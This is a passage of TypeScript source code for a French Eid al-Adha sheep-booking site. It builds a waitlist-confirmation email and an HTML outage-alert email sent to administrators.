        ? `<table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="background:#F7F3ED;border-radius:12px;margin:0 0 24px;">
      <tr><td style="padding:18px 22px;">
        <table role="presentation" width="100%" cellpadding="0" cellspacing="0">
          ${row(t("Ouverture des réservations"), bookingStartLabel(locale))}
          ${row(t("Aïd al-Adha, date à confirmer"), aidLabel(locale, "long"))}
          ${row(t("Prix par mouton"), t("{price}€ tout inclus", { price: PRICE_AMOUNT }))}
        </table>
      </td></tr>
    </table>`
        : ""
    }
    <p style="margin:0 0 14px;color:#5C5347;font-size:14px;line-height:1.7;">
      ${t("Pour être sûr de recevoir notre message, ajoutez noreply@qurbaniya.fr à vos contacts. Une question ? Répondez simplement à cet email.")}
    </p>
    <p style="margin:0 0 24px;color:#5C5347;font-size:14px;line-height:1.7;">
      ${t("Vous n'êtes pas à l'origine de cette inscription ? Utilisez le lien de désinscription ci-dessous, nous ne vous écrirons plus.")}
    </p>
    <p style="margin:0;color:#5C5347;font-size:13px;text-align:center;line-height:1.7;font-style:italic;font-family:Georgia,serif;">
      ${t("Qu'Allah accepte de vous et de nous — L'équipe Qurbaniya.")}
    </p>
  `,
    email,
    locale,
    t("Vous recevez cet email car cette adresse a été inscrite sur la liste d'attente de qurbaniya.fr")
  );

  const result = await sendEmail({
    from: FROM,
    to: email,
    replyTo: SUPPORT_EMAIL,
    headers: unsubscribeHeaders(email),
    subject: t("Liste d'attente Aïd al-Adha {year} : votre inscription est enregistrée", { year }),
    html,
  });

  console.log("Email waitlist confirmation sent:", result.data?.id ?? "ok");
  return result;
}

/* ═══════════════════════════════════════════
   ALERTE DE PANNE — destinée aux administrateurs
   ═══════════════════════════════════════════ */
export async function sendAdminAlert(
  to: string[],
  problems: { title: string; detail: string; action: string }[]
) {
  const subject =
    problems.length === 1
      ? `⚠️ ${problems[0].title}`
      : `⚠️ ${problems.length} problèmes à vérifier sur Qurbaniya`;

  const blocks = problems
    .map(
      (p) => `
      <div style="margin:0 0 20px;padding:18px 20px;background:#F7F3ED;border-left:4px solid #B8860B;border-radius:8px;">
        <p style="margin:0 0 8px;font-weight:bold;">${esc(p.title)}</p>
        <p style="margin:0 0 10px;color:#5C5347;font-size:14px;word-break:break-word;">${esc(p.detail)}</p>
        <p style="margin:0;font-size:14px;"><strong>À faire :</strong> ${esc(p.action)}</p>
      </div>`
    )
    .join("");

  return sendEmail({
    from: FROM,
    to,
    subject,
    html: emailLayout(
      `${blocks}${goldButton("Ouvrir le tableau de bord", `${getBaseUrl()}/admin`)}`,
      undefined,
      "fr",
      "Alerte automatique réservée aux administrateurs de qurbaniya.fr. Chaque problème n'est signalé qu'une fois."
    ),
  });
}
